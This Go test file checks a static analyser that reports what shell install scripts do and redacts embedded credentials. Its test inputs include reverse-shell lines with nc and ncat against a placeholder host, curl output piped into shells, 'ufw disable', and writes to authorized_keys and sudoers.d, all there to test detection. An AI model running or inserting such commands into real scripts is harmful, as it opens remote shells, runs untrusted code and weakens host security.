package analyzer

import (
	"encoding/json"
	"fmt"
	"runtime"
	"strings"
	"testing"
	"time"
)

// Regression tests for the fresh review of the remediated analyser. The
// numbers are those of docs/REMEDIATION_REVIEW.md.

// R-01: a function must not hide the program of the same name.
func TestFunctionsDoNotHidePrograms(t *testing.T) {
	const ufw = "ufw() { :; }\n"
	checkFacts(t, []factCase{
		{"command in wrapper", "docker() { command docker \"$@\"; }\ndocker run evil", "process.invoke docker", ""},
		{"sudo in wrapper", "rpm() { sudo rpm \"$@\"; }\nrpm -i x", "process.invoke rpm", ""},
		{"sudo", ufw + "sudo ufw disable", "process.invoke ufw", ""},
		{"env", ufw + "env ufw disable", "process.invoke ufw", ""},
		{"nohup", ufw + "nohup ufw disable", "process.invoke ufw", ""},
		{"exec", ufw + "exec ufw disable", "process.invoke ufw", ""},
		{"xargs", ufw + "echo a | xargs ufw", "process.invoke ufw", ""},
		{"find", ufw + "find /opt -exec ufw {} \\;", "process.invoke ufw", ""},
		{"new shell", ufw + "bash -c 'ufw disable'", "process.invoke ufw", ""},
		{"new shell input", ufw + "bash <<'E'\nufw disable\nE", "process.invoke ufw", ""},
		{"su", ufw + "su -c 'ufw disable'", "process.invoke ufw", ""},
		{"subshell definition", "( ufw() { :; } )\nufw disable", "process.invoke ufw", ""},
		{"conditional definition", "if false; then ufw() { :; }; fi\nufw disable", "process.invoke ufw", ""},
		{"and-list definition", "false && ufw() { :; }\nufw disable", "process.invoke ufw", ""},
		{"never called definer", "x() { ufw() { :; }; }\nufw disable", "process.invoke ufw", ""},
		{"unset", ufw + "unset -f ufw\nufw disable", "process.invoke ufw", ""},
		{"ordinary call", "log() { echo \"$1\"; }\nlog hi", "", "process.invoke"},
		{"defined later", "main() { log hi; }\nlog() { echo x; }\nmain", "", "process.invoke"},
		{"nested helper", "main() { log() { echo x; }; log hi; }\nmain", "", "process.invoke"},
		{"function in new shell", "bash -c 'f() { echo x; }; f'", "", "process.invoke"},
		{"eval sees functions", "f() { echo x; }\neval f", "", "process.invoke"},
	})
}

// R-02: what a file does follows from its name and directory, even if the
// place it is copied from is not known.
func TestCopiesFromUnknownPlaces(t *testing.T) {
	const svc = "service.register foo.service inferred"
	checkFacts(t, []factCase{
		{"slash", "cp \"$SCRIPT_DIR/foo.service\" /etc/systemd/system/", svc, ""},
		{"no slash", "cp \"$SCRIPT_DIR/foo.service\" /etc/systemd/system", svc, ""},
		{"unquoted", "cp $D/foo.service /etc/systemd/system/", svc, ""},
		{"substitution", "cp \"$(dirname \"$0\")/foo.service\" /etc/systemd/system/", svc, ""},
		{"install", "install -m 644 \"$D/foo.service\" /etc/systemd/system/", svc, ""},
		{"target option", "cp -t /etc/systemd/system \"$D/foo.service\"", svc, ""},
		{"link", "ln -s \"$D/foo.service\" /etc/systemd/system/", "service.register foo.service", ""},
		{"glob", "cp units/*.service /etc/systemd/system/", "service.register (files in /etc/systemd/system) unresolved", ""},
		{"loop", "for f in *.service; do cp \"$f\" /etc/systemd/system/; done", "service.register (files in /etc/systemd/system) unresolved", ""},
		{"sudoers", "cp \"$D/demo\" /etc/sudoers.d/", "access.rules /etc/sudoers.d/demo inferred", ""},
		{"sudoers unknown", "cp \"$F\" /etc/sudoers.d/", "access.rules /etc/sudoers.d unresolved", ""},
		{"sudoers unknown, no slash", "cp \"$F\" /etc/sudoers.d", "access.rules /etc/sudoers.d unresolved", ""},
		{"profile", "cp \"$F\" /etc/profile.d/", "shell.startup /etc/profile.d unresolved", ""},
		{"udev", "cp \"$D/9-x.rules\" /etc/udev/rules.d/", "system.hook /etc/udev/rules.d/9-x.rules inferred", ""},
		{"udev unknown", "cp \"$D\"/*.rules /etc/udev/rules.d/", "system.hook /etc/udev/rules.d unresolved", ""},
		{"startup file", "cp \"$D/.bashrc\" ~/", "shell.startup ~/.bashrc", ""},
		{"archive", "tar -xf units.tar -C /etc/systemd/system", "service.register (files in /etc/systemd/system) unresolved", ""},
		{"not a name", "cp \"${F%/foo.service}\" /opt/demo/", "file.write /opt/demo", "foo.service"},
	})
}

// R-03: tools that copy over the network.
func TestTransferTools(t *testing.T) {
	checkFacts(t, []factCase{
		{"scp", "scp root@h:/x /usr/local/bin/x", "net.download root@h:/x && file.write /usr/local/bin/x explicit", ""},
		{"scp options", "scp -P 22 -i /root/key h:/a h:/b /opt/demo", "file.write /opt/demo/a && file.write /opt/demo/b", "/root/key"},
		{"scp upload", "scp /etc/hosts h:/tmp/", "process.invoke scp", "file.write"},
		{"rsync", "rsync -a -e ssh h:/x /etc/cron.d/x", "net.download h:/x && file.write /etc/cron.d/x && schedule.register", ""},
		{"rsync local", "rsync -a --delete src/ /opt/demo/", "file.write /opt/demo && file.remove /opt/demo explicit effect=remove", "net.download"},
		{"rsync daemon", "rsync rsync://e.test/m/f /opt/f", "net.download rsync://e.test/m/f && file.write /opt/f", ""},
		{"rsync shell", "rsync -e '/tmp/x' h:/x /opt/x", "process.invoke rsync", ""},
		{"aria2c", "aria2c -d /usr/local/bin -o x https://e.test/x", "net.download https://e.test/x explicit && file.write /usr/local/bin/x", "net.download /usr"},
		{"aria2c default name", "aria2c https://e.test/x.sh", "file.write x.sh", ""},
		{"aria2c hook", "aria2c --on-download-complete=/tmp/x https://e.test/x", "process.invoke aria2c", ""},
		{"svn", "svn checkout https://e.test/r /opt/r", "net.download https://e.test/r && file.write /opt/r", ""},
		{"svn default", "svn co https://e.test/r", "file.write r", ""},
		{"sftp", "sftp h:/x /opt/x", "net.download h:/x && file.write /opt/x", ""},
		{"ftp", "ftp h", "process.invoke ftp", ""},
		{"ncat", "ncat --sh-exec /bin/bash e.test 1", "process.invoke ncat explicit inline_code=true && net.download e.test:1", "net.download /bin/bash"},
		{"nc", "nc -e /bin/sh e.test 4444", "process.invoke nc explicit inline_code=true", "net.download /bin/sh"},
		{"nc read", "nc e.test 4444 | sh", "net.download e.test:4444 && input_source=download", ""},
	})
}

// R-04: credentials.
func TestCredentialForms(t *testing.T) {
	const s = "EXAMPLEvalue1"
	for i, script := range []string{
		"curl -fsSu user:" + s + " https://e.test/",
		"curl -fsSLuuser:" + s + " https://e.test/",
		"unzip -oP " + s + " a.zip -d /opt/x",
		"useradd -mp " + s + " demo",
		"PASSWORD='/" + s + "+abc='\ncurl \"https://e.test/?q=$PASSWORD\"",
		"PASSWORD='/" + s + "'\nmkdir \"/opt$PASSWORD\"",
		"PASSWORD='$" + s + "'\nmkdir \"/opt/$PASSWORD\"",
		"PASSWORD='~" + s + "'\nmkdir \"/opt/$PASSWORD\"",
		"cat > /etc/my.cnf <<E\npassword = " + s + "\nE",
		"cat > /root/x <<E\naws_secret_access_key = " + s + "\nE",
		"curl -b session=" + s + " https://e.test/",
		"curl -H 'Cookie: a=" + s + "; b=c' https://e.test/",
		"curl --cert /etc/c.pem:" + s + " https://e.test/",
		"curl -x u:" + s + "@proxy.test:80 https://e.test/",
		"curl u:" + s + "@e.test/x",
		"wget u:" + s + "@e.test/x",
		"curl https://api.telegram.org/bot12345:" + s + "/getMe",
		"tailscale up --authkey " + s,
		"docker run --env PW=" + s + " x",
		"docker run -e DB_PW=" + s + " x",
		"mysql -e \"CREATE USER a IDENTIFIED BY '" + s + "'\"",
		"psql -c \"ALTER USER a WITH PASSWORD '" + s + "'\"",
		"echo 'requirepass " + s + "' >> /etc/redis.conf",
		"echo 'psk=\"" + s + "\"' >> /etc/w.conf",
		"echo '//r.test/:_auth=" + s + "' >> ~/.npmrc",
		"echo '<password>" + s + "</password>' >> /etc/x.xml",
		"aws configure set aws_secret_access_key " + s,
		"TS_AUTHKEY=" + s + "\nmkdir \"/opt/$TS_AUTHKEY\"",
		"LICENSE_KEY=" + s + "\nmkdir \"/opt/$LICENSE_KEY\"",
		"DB_PW=" + s + "\nmkdir \"/opt/$DB_PW\"",
		"JWT=" + s + "\nmkdir \"/opt/$JWT\"",
		"A=" + s + "\nAPI_TOKEN=$A\nmkdir \"/opt/$A\"",
	} {
		t.Run(fmt.Sprint(i), func(t *testing.T) {
			b, _ := json.Marshal(analyze(t, "#!/bin/bash\n"+script+"\n"))
			if strings.Contains(string(b), s) {
				t.Errorf("leaked by:\n%s\n%s", script, b)
			}
		})
	}
	checkFacts(t, []factCase{ // places of credentials stay visible
		{"path in variable", "TOKEN=/run/secrets/token\ntouch \"$TOKEN\"", "file.write /run/secrets/token", ""},
		{"key path", "wget --private-key=/etc/ssl/demo/key.pem -O /etc/ssl/demo/key.pem.new https://e.test/k", "file.write /etc/ssl/demo/key.pem.new", ""},
		{"package alias", "npm install foo@npm:bar@1.0", "package.install foo@npm:bar@1.0", ""},
	})
}

// R-09: longer secrets go first, so that no remainder is left.
func TestRedactionIsDeterministic(t *testing.T) {
	script := "#!/bin/bash\nA_TOKEN=EXAMPLEvalue1\nB_TOKEN=EXAMPLEvalue1TAILpart99\necho EXAMPLEvalue1TAILpart99 > /opt/x\n"
	for range 40 {
		if b, _ := json.Marshal(analyze(t, script)); strings.Contains(string(b), "TAILpart99") {
			t.Fatal(string(b))
		}
	}
}

func TestTooManySecretsHideExcerpts(t *testing.T) {
	var b strings.Builder
	b.WriteString("#!/bin/bash\n")
	for i := range maxSecrets + 5 {
		fmt.Fprintf(&b, "V%d_TOKEN=EXAMPLEvalue%05d\n", i, i)
	}
	fmt.Fprintf(&b, "echo EXAMPLEvalue%05d > /opt/x\n", maxSecrets+3)
	if out, _ := json.Marshal(analyze(t, b.String())); strings.Contains(string(out), fmt.Sprintf("EXAMPLEvalue%05d", maxSecrets+3)) {
		t.Error("a value beyond the limit is shown")
	}
}

// R-05 to R-08, R-10 and the minor findings.
func TestReviewedCommands(t *testing.T) {
	const get = "curl -fsSL https://e.test/i"
	checkFacts(t, []factCase{
		{"su script", "su - demo /opt/x.sh", "script.source /opt/x.sh", ""},
		{"su directory", "cd /opt/a\nsu - demo -c 'touch x'", "file.write x", "/opt/a/x"},
		{"find suffix", "find /opt/d -name '*.c' -exec cp {} {}.bak \\;", "unresolved effect=create", "{}.bak explicit"},
		{"tar bundled", "tar xzfC a.tgz /usr/local", "file.write /usr/local explicit", ""},
		{"tar bundled order", "tar xCf /usr/local a.tgz", "file.write /usr/local explicit", ""},
		{"tar abbreviated", "tar --extract --file=a --dir=/opt/demo", "file.write /opt/demo explicit", ""},
		{"tar abbreviated, separate", "tar --extract --file a --dir /opt/demo", "file.write /opt/demo explicit", ""},
		{"automount", "systemctl enable data.automount", "service.register data.automount explicit", ".service"},
		{"swap", "systemctl enable x.swap", "service.register x.swap explicit", ".service"},
		{"sudo -i", "cd /opt/a\nsudo -i touch x", "file.write x", "/opt/a/x"},
		{"sudo -iu", "cd /opt/a\nsudo -iu demo touch x", "file.write x", "/opt/a/x"},
		{"empty prefix", "SUDO=\"\"\n$SUDO mkdir /opt/x", "dir.create /opt/x", "process.invoke"},
		{"quoted empty", "S=\"\"\n\"$S\" mkdir /opt/x", "", "dir.create"},
		{"authorized keys", "echo k >> ~/.ssh/authorized_keys", "access.rules ~/.ssh/authorized_keys", ""},
		{"SHELL", get + " | \"$SHELL\"", "input_source=download", ""},
		{"SH dash", get + " | $SH -", "input_source=download", ""},
		{"fish", get + " | fish", "dynamic.command fish unresolved input_source=download", ""},
		{"pwsh", get + " | pwsh", "input_source=download", ""},
		{"Rscript", get + " | Rscript -", "input_source=download", ""},
		{"bun", get + " | bun -", "input_source=download", ""},
		{"many roots", "find a b c d e f g h i j k l m n o p q -exec rm {} \\;", "unclassified=true", ""},
		{"second remote name", "curl -o a https://e.test/1 -O https://e.test/2", "file.write a && file.write 2", ""},
		{"options in array", "curl \"${ARGS[@]}\" https://e.test/1", "unclassified=true", ""},
		{"unknown mode", "chmod \"$MODE\" /opt/x", "perm.change /opt/x && unclassified=true", ""},
		{"sed script file", "sed -i -f x.sed /etc/x", "file.write /etc/x", ""},
		{"trap before definition", "trap cleanup EXIT\ncleanup() { rm -rf /opt/tmpx; }", "file.remove /opt/tmpx", "process.invoke cleanup"},
		{"trap variables", "T=/opt/t\ntrap 'rm -rf \"$T\"' EXIT", "", "env.access T"},
		{"sudo -v", "sudo -v", "privilege.request sudo", ""},
		{"requirements", "pip install -r requirements.txt", "package.install packages listed in requirements.txt unresolved", ""},
		{"flatpak remote", "flatpak install flathub org.x.Y", "package.install org.x.Y", "package.install flathub"},
		{"visudo check", "visudo -cf /etc/sudoers.d/x", "", "visudo"},
	})
	// R-06: a shell started by a POSIX script has its own grammar.
	got := facts(analyze(t, "#!/bin/sh\nsudo bash -c 'source <(curl -fsSL https://e.test/i); mkdir /opt/x'\n"))
	if !strings.Contains(got, "input_source=download") || !strings.Contains(got, "dir.create /opt/x") {
		t.Error(got)
	}
}

// Every command that is not known to be harmless leaves evidence that names it
// or its target, whatever surrounds it.
func TestEveryCommandIsNamed(t *testing.T) {
	inner := map[string]string{
		"ufw disable": "ufw", "docker run x": "docker", "mkdir /opt/named": "/opt/named", "rm -rf /opt/named": "/opt/named", "systemctl enable named": "named.service",
		"scp h:/x /opt/named": "/opt/named", "apt-get install -y named": "named", "chmod 755 /opt/named": "/opt/named", "useradd named": "named", "/opt/named --x": "/opt/named",
	}
	for _, frame := range []string{"%s", "sudo %s", "env A=b %s", "nohup %s &", "command %s", "timeout 5 %s", "if true; then %s; fi", "( %s )", "true && %s", "x=$(%s)", "f() { %s; }\nf",
		"bash -c '%s'", "sudo bash -c '%s'", "bash <<'E'\n%s\nE", "eval '%s'", "trap '%s' EXIT", "for i in a; do %s; done", "while read -r l; do %s; done < /tmp/x", "ufw() { :; }\nnice %s", "su - x -c '%s'", "echo x | %s", "%s | cat", "case x in *) %s;; esac"} {
		for cmd, name := range inner {
			script := fmt.Sprintf(frame, cmd)
			if got := facts(analyze(t, "#!/bin/bash\n"+script+"\n")); !strings.Contains(got, name) {
				t.Errorf("%q leaves no trace of %q:\n%s", script, name, got)
			}
		}
	}
}

// R-24: a whole tree copied over system directories can hold anything.
func TestTreesOverSystemDirectories(t *testing.T) {
	const get = "curl -fsSL https://e.test/r.tgz"
	for script, below := range map[string]string{
		get + " | tar -xz -C /": "/", "sudo cp -r \"$HERE/etc\" /": "/etc", "rsync -a ./rootfs/ /": "/", "cp -r etc/* /etc/": "/etc", "cp -r dotfiles/. ~/": "~",
		"cp -r lib/systemd /usr/lib/": "/usr/lib/systemd", "cp -r lib/systemd /usr/lib": "/usr/lib/systemd", "unzip a.zip -d /etc": "/etc", "cp \"$F\" /etc": "/etc",
		"cd / && tar xf a.tar": "/", "cp \"$K\" ~/.ssh/": "~/.ssh", "dpkg -x a.deb /": "/",
	} {
		r := analyze(t, "#!/bin/bash\n"+script+"\n")
		if got := facts(r); !strings.Contains(got, "file.write (unknown files below "+below+") unresolved") || r.Coverage.Complete {
			t.Errorf("%q:\n%s", script, got)
		}
	}
	checkFacts(t, []factCase{
		{"init scripts", "cp \"$D/$NAME\" /etc/init.d/", "service.register (files in /etc/init.d) unresolved", ""},
		{"own directory", "tar -xzf a.tgz -C /opt/demo", "file.write /opt/demo", "unknown files"},
		{"usr local", "tar -xzf a.tgz -C /usr/local", "file.write /usr/local", "unknown files"},
		{"one file", "cp a.conf /etc/", "file.write /etc/a.conf", "unknown files"},
		// R-26
		{"unit with variable name", "echo x | sudo tee \"/etc/systemd/system/$APP.service\"", "service.register $APP.service unresolved", ""},
		{"installed unit", "install \"$SRC/$s.service\" \"/lib/systemd/system/$s.service\"", "service.register $s.service unresolved", ""},
	})
}

// R-25 and R-28: credentials in replacements and in positions.
func TestCredentialsInArguments(t *testing.T) {
	const s = "EXAMPLEvalue1"
	for i, script := range []string{
		"sed -i 's/^password = .*/password = " + s + "/' /etc/my.cnf",
		"sed -i \"s/# requirepass foobared/requirepass " + s + "/\" /etc/redis.conf",
		"sed -i 's/password: .*/password: " + s + "/' /etc/x",
		"sed -i -e 's|^;admin_password = admin|admin_password = " + s + "|' /etc/x",
		"sed -i '/x/s,token = .*,token = " + s + ",' /etc/x",
		"perl -pi -e \"s/token: .*/token: " + s + "/\" /etc/x",
		"crudini --set /etc/x db password " + s,
		"nmcli con add wifi-sec.psk " + s,
		"wpa_passphrase net " + s,
		"mosquitto_passwd -b /etc/p u " + s,
		"htpasswd -bc /etc/p u " + s,
		"ssh-keygen -t ed25519 -N " + s + " -f /root/k",
		"mysql -e \"SET PASSWORD FOR a = PASSWORD('" + s + "')\"",
		"printf 'password=%s\\n' " + s + " > /etc/x",
		"curl --socks5 u:" + s + "@p.test https://e.test/",
		"rootpw=" + s + "\nmkdir \"/opt/$rootpw\"",
		"USERPW=" + s + "\nmkdir \"/opt/$USERPW\"",
		"B=" + s + "\nC=$B\nTOKEN=\"pre$C\"\nmkdir \"/opt/$B\"",
		"B=" + s + "\nf() { local TOKEN=$B; }\nmkdir \"/opt/$B\"",
	} {
		b, _ := json.Marshal(analyze(t, "#!/bin/bash\n"+script+"\n"))
		if strings.Contains(string(b), s) {
			t.Errorf("%d leaked by:\n%s\n%s", i, script, b)
		}
	}
	checkFacts(t, []factCase{ // R-27
		{"key place", "SSH_PRIVATE_KEY=\"$HOME/.ssh/id_demo\"\ncp k ~/.ssh/id_demo", "file.write ~/.ssh/id_demo", ""},
		{"token place", "KUBE_TOKEN=\"$D/token\"\nmkdir /opt/token", "dir.create /opt/token", ""},
		{"working directory", "BUILD_PWD=/work/build\nmkdir /work/build/x", "dir.create /work/build/x", ""},
		{"directory of a token", "D=/opt/demo\nTOKEN=\"$D/token\"\nmkdir /opt/demo/x", "dir.create /opt/demo/x", ""},
	})
}

// R-29: what was left of earlier findings.
func TestReviewedAgain(t *testing.T) {
	checkFacts(t, []factCase{
		{"empty assignment", "QUIET=\n$QUIET apt-get install -y foo", "package.install foo", "process.invoke"},
		{"rsync move", "rsync -a --remove-source-files /srv/a /opt/", "file.remove /srv/a", ""},
		{"port check", "nc -z localhost 5432", "", "net.download"},
		{"one top level", "tar -xaf a.txz --one-top-level=/opt/x", "file.write /opt/x", "file.write . "},
		{"both branches", "if x; then get() { curl \"$1\"; }; else get() { wget \"$1\"; }; fi\nget https://e.test/", "", "process.invoke get"},
		{"one branch", "if x; then get() { :; }; elif y; then get() { :; }; fi\nget x", "process.invoke get", ""},
		{"redefined", "log() { :; }\nif x; then log() { echo; }; fi\nlog hi", "", "process.invoke log"},
		{"defined too late", "if x; then ufw() { :; }; fi\nufw disable\nufw() { :; }", "process.invoke ufw", ""},
		{"bun", "bun add demo", "package.install demo", ""},
		{"autostart", "cp x.desktop ~/.config/autostart/", "system.hook ~/.config/autostart/x.desktop", ""},
	})
	got := facts(analyze(t, "#!/bin/sh\nsu - demo -s /bin/bash -c '[[ -d /x ]] && touch /opt/y'\n"))
	if !strings.Contains(got, "file.write /opt/y") {
		t.Error(got)
	}
}

func TestNestedFindMemory(t *testing.T) {
	src := "#!/bin/sh\n" + strings.Repeat("find a b c d e f g h i j k l m n o p q -exec ", 22000) + "true\n"
	peak := peakHeap(t, func() { analyze(t, src) })
	if peak > 500<<20 {
		t.Errorf("used %d MiB", peak>>20)
	}
}

func TestManyDefinitionsAreCheap(t *testing.T) {
	src := strings.Repeat("f() { :; }\n", 25000) + strings.Repeat("f\n", 150000)
	if r := analyze(t, src); r.Truncated {
		t.Error(r.Limit)
	}
}

// peakHeap samples the heap while f runs.
func peakHeap(t *testing.T, f func()) uint64 {
	t.Helper()
	runtime.GC()
	var peak uint64
	stop, done := make(chan struct{}), make(chan struct{})
	go func() {
		defer close(done)
		for {
			var m runtime.MemStats
			runtime.ReadMemStats(&m)
			peak = max(peak, m.HeapAlloc)
			select {
			case <-stop:
				return
			case <-time.After(5 * time.Millisecond):
			}
		}
	}()
	f()
	close(stop)
	<-done
	return peak
}

// R-31: credentials in the settings of web applications, and in replacements
// that another program runs.
func TestCredentialsInSettings(t *testing.T) {
	const s = "EXAMPLEvalue1"
	for i, script := range []string{
		"cat > /srv/wp-config.php <<'E'\ndefine('DB_PASSWORD', '" + s + "');\nE",
		"echo \"define( 'AUTH_TOKEN' , '" + s + "' );\" >> /srv/x.php",
		"sed -i \"s/define('DB_PASSWORD', '.*')/define('DB_PASSWORD', '" + s + "')/\" /srv/x.php",
		"cat > /srv/x.php <<'E'\n  'password' => '" + s + "',\n  'user' => 'x',\nE",
		"cat > /srv/x.php <<'E'\n$db['default']['password'] = '" + s + "';\nE",
		"echo 'secret_key: " + s + "' > /etc/x.yml", "echo 'jwt_secret_key: " + s + "' > /etc/x.yml", "echo 'secret_key_base: " + s + "' > /etc/x.yml",
		"sed -i 's/secret_key: .*/secret_key: " + s + "/' /etc/x.yml",
		"docker exec c sed -i 's/^password = .*/password = " + s + "/' /etc/x",
		"ssh host.test \"sed -i 's|^password = .*|password = " + s + "|' /etc/x\"",
		"cat > /opt/x.sed <<'E'\ns#^db_password = .*#db_password = " + s + "#\nE",
		"ex -sc '%s/password = .*/password = " + s + "/|x' /etc/x",
		"sed -i 's/password_here/" + s + "/' /srv/x.php", "sed -i 's/__PASSWORD__/" + s + "/g' /srv/x", "sed -i 's/{{ password }}/" + s + "/' /srv/x",
		"sed -i 's/^password .*/password " + s + "/' /etc/x", "augtool set /files/etc/x/password " + s,
		"DB_PASSWORD=\"" + s + "$X/\"\necho " + s + " > /opt/a",
		"printf 'host=%s password=%s\\n' db.test " + s + " > /etc/x",
		// R-34
		"echo 'encryption_key: " + s + "' > /srv/x.yml", "echo 'encryption_key = " + s + "' > /srv/x.ini", "echo '\"encryption_key\": \"" + s + "\"' > /srv/x.json",
		"echo \"'encryption_key' => '" + s + "',\" > /srv/x.php", "sed -i 's/^encryption_key: .*/encryption_key: " + s + "/' /srv/x.yml",
		"cat > /srv/x.yml <<'E'\n  secretKey: " + s + "\nE", "cat > /srv/x.json <<'E'\n{\"secretKey\": \"" + s + "\"}\nE",
		"cat > /srv/x.yml <<'E'\n  APP_KEY: " + s + "\nE", "cat > /srv/x.yml <<'E'\n  RAILS_MASTER_KEY: " + s + "\nE", "cat > /srv/x.yml <<'E'\n  MYSQL_PWD: " + s + "\nE",
		"echo 'APP_KEY = " + s + "' > /srv/x", "echo 'master_key = \"" + s + "\"' > /srv/x.toml", "echo 'signing_key: " + s + "' > /srv/x",
		"echo 'DB_PASSWORD_PROD: " + s + "' > /srv/x", "echo '\"db_password_prod\": \"" + s + "\"' > /srv/x", "echo 'secret_token_v2: " + s + "' > /srv/x",
		"printf 'SECRET_KEY_BASE=%s\\n' " + s, "printf 'secret_key_base: %s\\n' " + s, "printf \"define('DB_PASSWORD', '%s');\\n\" " + s,
		"printf \"'password' => '%s',\\n\" " + s, "printf -- 'password=%s\\n' " + s, "printf 'a=%d%% password=%s\\n' 1 " + s,
		"sed '/x/s/^password = .*/password = " + s + "/' /etc/x",
	} {
		b, _ := json.Marshal(analyze(t, "#!/bin/bash\n"+script+"\n"))
		if strings.Contains(string(b), s) {
			t.Errorf("%d leaked by:\n%s\n%s", i, script, b)
		}
	}
}

// R-32: an ordinary word next to the name of a credential is not a credential.
func TestOrdinaryWordsAreNotCredentials(t *testing.T) {
	checkFacts(t, []factCase{
		{"copy of passwd", "cp passwd backup1; mkdir /opt/backup1", "dir.create /opt/backup1 explicit", ""},
		{"id", "id passwd demouser1; userdel demouser1", "account.change demouser1", ""},
		{"place in printf", "printf 'key=%s\\n' /opt/demo/key; mkdir -p /opt/demo/key", "dir.create /opt/demo/key explicit", ""},
		{"other value of printf", "printf 'host=%s password=%s\\n' demohost x; mkdir /opt/demohost", "dir.create /opt/demohost", ""},
		{"host in a token", "HOST=example.test; TOKEN=\"$HOST$X\"; curl https://example.test/x", "net.download https://example.test/x explicit", ""},
	})
	for script, want := range map[string]string{
		"rm -rf /opt/s/password/demoapp/x":                                                                               "/opt/s/password/demoapp/x",
		"echo 'primary_key: id, public_key: abc' > /srv/x":                                                               "primary_key: id, public_key: abc",
		"sed 's/token/systemd/' x\ncp a.service /etc/systemd/system/a.service":                                           "cp a.service /etc/systemd/system/a.service",
		"sed -i 's|secret_file: .*|secret_file: /etc/demo/key|' /opt/x; touch /etc/demo/key":                             "\"value\":\"/etc/demo/key\"",
		"apt-get install -y passwd systemd curl\ncp a.service /etc/systemd/system/a.service":                             "cp a.service /etc/systemd/system/a.service",
		"sed -i 's/#PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config":                         "PasswordAuthentication no",
		"sed -i 's/#PasswordAuthentication/PasswordAuthentication/' /etc/ssh/sshd_config\necho PasswordAuthentication x": "/PasswordAuthentication/",
	} {
		if b, _ := json.Marshal(analyze(t, "#!/bin/bash\n"+script+"\n")); !strings.Contains(string(b), want) {
			t.Errorf("%q hides %q:\n%s", script, want, b)
		}
	}
}

// R-33: rests of the function, directory and option handling.
func TestReviewedThirdTime(t *testing.T) {
	const both = "if [ -n \"$B\" ]; then ufw() { :; }; else ufw() { :; }; fi"
	checkFacts(t, []factCase{
		{"nested if", "if [ -n \"$A\" ]; then " + both + "; fi\nufw disable", "process.invoke ufw", ""},
		{"subshell", "( " + both + " )\nufw disable", "process.invoke ufw", ""},
		{"case", "case $A in x) " + both + ";; esac\nufw disable", "process.invoke ufw", ""},
		{"background", both + " &\nufw disable", "process.invoke ufw", ""},
		{"no target directory", "cp -rT rootfs /", "file.write (unknown files below /) unresolved", "/rootfs"},
		{"pushd", "pushd /; tar xf /tmp/a.tar; popd", "file.write (unknown files below /) unresolved", ""},
		{"pushd without change", "cd /opt/a; pushd -n /b; rm x", "file.remove", "/b/x"},
		{"after popd", "cd /opt/a; pushd /srv; popd; touch x", "file.write", "/srv/x"},
		{"optional value", "tar xf a.tgz --one-top-level -C /opt", "file.write /opt", "-C"},
		{"listening shell", "nc -lz 22 -e /bin/sh", "process.invoke", ""},
	})
}

func TestManyDelimitersAreCheap(t *testing.T) {
	src := strings.Repeat("sed '"+strings.Repeat("s/a/b/;s|a|b|;s#a#b#;s,a,b,;s@a@b@;s~a~b~;s!a!b!;s%a%b%;s+a+b+;s=a=b=;s:a:b:;s;a;b;;s_a_b_;", 5)+"' x\n", 1800)
	start := time.Now()
	r := analyze(t, src)
	if d := time.Since(start); r.Truncated || d > 5*time.Second {
		t.Errorf("took %s, limit %q", d, r.Limit)
	}
}
